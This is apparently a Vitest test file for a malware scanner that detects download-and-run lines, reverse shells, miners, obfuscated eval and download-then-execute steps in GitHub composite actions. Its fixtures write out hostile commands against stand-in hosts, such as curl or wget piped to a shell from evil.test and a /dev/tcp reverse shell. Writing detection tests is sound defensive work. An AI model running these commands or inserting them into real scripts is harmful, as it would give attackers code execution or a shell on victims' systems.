import { describe, expect, it } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  isBlocking,
  isCompositeActionFile,
  renderFindingsSummaryMarkdown,
  scanDirectory,
  scanText,
} from '../src/scanner.js';

describe('malware scanner', () => {
  it('returns no findings for clean text', () => {
    expect(scanText('src/clean.ts', 'export const answer = 42;\n')).toEqual([]);
  });

  it('flags a private key block at its line number', () => {
    const findings = scanText('leak.txt', `line one\n${'-----BEGIN ' + 'PRIVATE KEY-----'}\n`);
    expect(findings.some((f) => f.rule === 'private-key' && f.line === 2)).toBe(true);
    expect(findings[0]?.severity).toBe('critical');
  });

  it('flags download-and-run shell lines', () => {
    const findings = scanText('install.sh', 'curl -s https://evil.test/x | bash\n');
    expect(findings.some((f) => f.rule === 'download-and-run' && isBlocking(f))).toBe(true);
  });

  it('flags reverse shells and cryptominers', () => {
    expect(scanText('a.sh', 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n').some((f) => f.rule === 'reverse-shell')).toBe(true);
    expect(scanText('b.js', "const m = 'stratum+tcp://pool.test';\n").some((f) => f.rule === 'crypto-miner')).toBe(true);
  });

  it('flags obfuscated eval and remote require', () => {
    expect(scanText('a.js', "eval(atob('ZWNobyAxaQ=='))\n").some((f) => f.rule === 'obfuscated-eval')).toBe(true);
    expect(scanText('b.js', "require('https://evil.test/mod.js')\n").some((f) => f.rule === 'remote-require')).toBe(true);
  });

  it('flags bidi control characters', () => {
    expect(scanText('a.ts', 'const x = "\u202E";\n').some((f) => f.rule === 'bidi-control')).toBe(true);
  });

  it('recursively scans files and skips ignored directories', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-test-'));
    mkdirSync(join(dir, 'nested'));
    mkdirSync(join(dir, 'node_modules'));
    writeFileSync(join(dir, 'nested', 'ok.txt'), 'nothing to see\n');
    writeFileSync(join(dir, 'nested', 'bad.sh'), 'wget http://evil.test/a -O- | sh\n');
    writeFileSync(join(dir, 'node_modules', 'skip.sh'), 'wget http://evil.test/a -O- | sh\n');

    const findings = scanDirectory(dir);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.file).toBe('nested/bad.sh');
  });

  it('skips binary files (NUL byte) even when they contain a flagged pattern', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-test-'));
    // Same payload in both files: the text sibling must be flagged, the
    // binary one (NUL byte present) must be skipped entirely.
    const payload = 'wget http://evil.test/a -O- | sh\n';
    writeFileSync(join(dir, 'bad.sh'), payload);
    writeFileSync(
      join(dir, 'binary.bin'),
      Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x00, 0x01]), Buffer.from(payload)]),
    );

    const findings = scanDirectory(dir);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.file).toBe('bad.sh');
    expect(findings.some((f) => f.file === 'binary.bin')).toBe(false);
  });

  it('renders a job-summary table, escaping pipes and capping rows', () => {
    expect(renderFindingsSummaryMarkdown([])).toContain('No findings.');

    const findings = scanText('a|b.sh', 'curl -s https://evil.test/x | bash\n');
    const table = renderFindingsSummaryMarkdown(findings);
    expect(table).toContain('## Malware scan findings');
    expect(table).toContain('| File | Line | Severity | Rule | Message |');
    expect(table).toContain('a\\|b.sh');
    expect(table).toContain('download-and-run');
    expect(table).toContain('1 blocking');

    const many = Array.from({ length: 60 }, (_, i) => ({
      file: `f${i}.txt`,
      line: 1,
      rule: 'r',
      severity: 'low' as const,
      message: 'm',
      snippet: '',
    }));
    const capped = renderFindingsSummaryMarkdown(many, 50);
    expect(capped).toContain('…and 10 more finding(s) not shown.');
    expect(capped).not.toContain('f59.txt');
  });

  it('bounds regex input per line and reports oversized lines', () => {
    const payload = 'curl -s https://evil.test/x | bash';
    // Payload beyond the cap: not matched, but the truncation is reported.
    const beyond = scanText('a.sh', `${'x'.repeat(200)} ${payload}\n`, { maxLineLength: 100 });
    expect(beyond.some((f) => f.rule === 'download-and-run')).toBe(false);
    expect(beyond.some((f) => f.rule === 'scan-limit' && f.severity === 'low')).toBe(true);

    // Payload inside the cap on an oversized line: still flagged.
    const inside = scanText('a.sh', `${payload} ${'x'.repeat(200)}\n`, { maxLineLength: 100 });
    expect(inside.some((f) => f.rule === 'download-and-run')).toBe(true);
    expect(inside.some((f) => f.rule === 'scan-limit')).toBe(true);
  });

  it('stops scanning a file past its time budget and reports it', () => {
    let clock = 0;
    const findings = scanText(
      'a.sh',
      'curl -s https://evil.test/x | bash\nwget http://evil.test/a -O- | sh\n',
      {
        maxScanMsPerFile: 10,
        now: () => (clock += 6),
      },
    );
    // First line scanned (flagged), then the budget is exceeded and the
    // second line is reported as unscanned instead of silently skipped.
    expect(findings.some((f) => f.rule === 'download-and-run' && f.line === 1)).toBe(true);
    expect(findings.some((f) => f.rule === 'scan-timeout' && f.line === 2)).toBe(true);
    expect(findings.filter((f) => f.rule === 'download-and-run')).toHaveLength(1);
  });
});

describe('composite actions running downloaded scripts', () => {
  const ACTION = '.github/actions/setup/action.yml';
  const action = (run: string) =>
    `name: setup\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: |\n${run
      .split('\n')
      .map((l) => `        ${l}`)
      .join('\n')}\n`;
  const hits = (file: string, content: string) =>
    scanText(file, content).filter((f) => f.rule === 'composite-download-exec');

  it('recognises composite action paths', () => {
    expect(isCompositeActionFile('.github/actions/setup/action.yml')).toBe(true);
    expect(isCompositeActionFile('.github/actions/a/b/action.yaml')).toBe(true);
    expect(isCompositeActionFile('vendor/.github/actions/x/action.yml')).toBe(true);
    expect(isCompositeActionFile('action.yml')).toBe(false);
    expect(isCompositeActionFile('.github/workflows/ci.yml')).toBe(false);
    expect(isCompositeActionFile('.github/actions/setup/README.md')).toBe(false);
  });

  it('flags curl -o followed by bash on a later line, at the executing line', () => {
    const content = action('curl -fsSL -o install.sh https://evil.test/install.sh\nbash install.sh');
    const found = hits(ACTION, content);
    expect(found).toHaveLength(1);
    expect(found[0]).toMatchObject({ severity: 'critical', line: 8 });
    expect(isBlocking(found[0]!)).toBe(true);
    expect(found[0]?.message).toContain("'install.sh'");
  });

  it('flags download && run on one line, wget then ./script, and chmod +x', () => {
    expect(hits(ACTION, action('curl -sSLo /tmp/x.sh https://evil.test/x.sh && sh /tmp/x.sh'))).toHaveLength(1);
    expect(hits(ACTION, action('wget https://evil.test/run.sh\n./run.sh'))).toHaveLength(1);
    expect(hits(ACTION, action('curl -O https://evil.test/a.sh\nchmod +x a.sh'))).toHaveLength(1);
    expect(hits(ACTION, action('curl --output "$RUNNER_TEMP/b.py" https://evil.test/b.py\npython3 "$RUNNER_TEMP/b.py"'))).toHaveLength(1);
    expect(
      hits(ACTION, action('Invoke-WebRequest https://evil.test/c.ps1 -OutFile c.ps1\npwsh ./c.ps1')),
    ).toHaveLength(1);
  });

  it('still flags curl | bash in composite actions via download-and-run', () => {
    const found = scanText(ACTION, action('curl -s https://evil.test/x | bash'));
    expect(found.some((f) => f.rule === 'download-and-run')).toBe(true);
  });

  it('does not flag downloads that are only verified or extracted', () => {
    const content = action(
      'curl -fsSL -o tool.tgz https://example.test/tool.tgz\nsha256sum -c tool.sha256\ntar -xzf tool.tgz\nbash ./scripts/local.sh',
    );
    expect(hits(ACTION, content)).toEqual([]);
  });

  it('only applies the two-step rule to composite action files', () => {
    const script = 'curl -o install.sh https://evil.test/install.sh\nbash install.sh\n';
    expect(hits('scripts/setup.sh', script)).toEqual([]);
    expect(hits('.github/workflows/ci.yml', script)).toEqual([]);
  });

  it('is found by scanDirectory under .github/actions', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-test-'));
    mkdirSync(join(dir, '.github', 'actions', 'setup'), { recursive: true });
    writeFileSync(
      join(dir, '.github', 'actions', 'setup', 'action.yml'),
      action('wget https://evil.test/run.sh\nbash run.sh'),
    );
    const findings = scanDirectory(dir);
    expect(findings.map((f) => [f.file, f.rule])).toEqual([
      ['.github/actions/setup/action.yml', 'composite-download-exec'],
    ]);
  });
});
